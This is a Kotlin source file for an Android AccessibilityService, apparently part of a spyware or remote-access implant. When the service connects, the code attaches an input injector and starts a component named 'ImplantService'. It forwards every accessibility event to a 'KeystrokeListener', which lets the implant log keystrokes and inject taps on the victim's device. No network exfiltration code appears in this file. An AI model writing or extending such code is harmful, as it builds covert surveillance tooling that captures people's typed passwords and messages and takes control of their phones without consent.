package com.platform.agent.accessibility

import android.accessibilityservice.AccessibilityService
import android.content.Intent
import android.view.accessibility.AccessibilityEvent
import com.platform.agent.core.Logx
import com.platform.agent.service.ImplantService

class UiAccessibilityService : AccessibilityService() {

    override fun onServiceConnected() {
        super.onServiceConnected()
        InputInjector.attachService(this)
        Logx.i("UiAccessibilityService", "Accessibility service connected")
        ImplantService.start(applicationContext)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event != null) {
            KeystrokeListener.onAccessibilityEvent(this, event)
        }
    }

    override fun onInterrupt() {
        Logx.w("UiAccessibilityService", "Accessibility service interrupted")
    }

    override fun onUnbind(intent: Intent?): Boolean {
        InputInjector.attachService(null)
        Logx.i("UiAccessibilityService", "Accessibility service unbound")
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        InputInjector.attachService(null)
        super.onDestroy()
    }
}
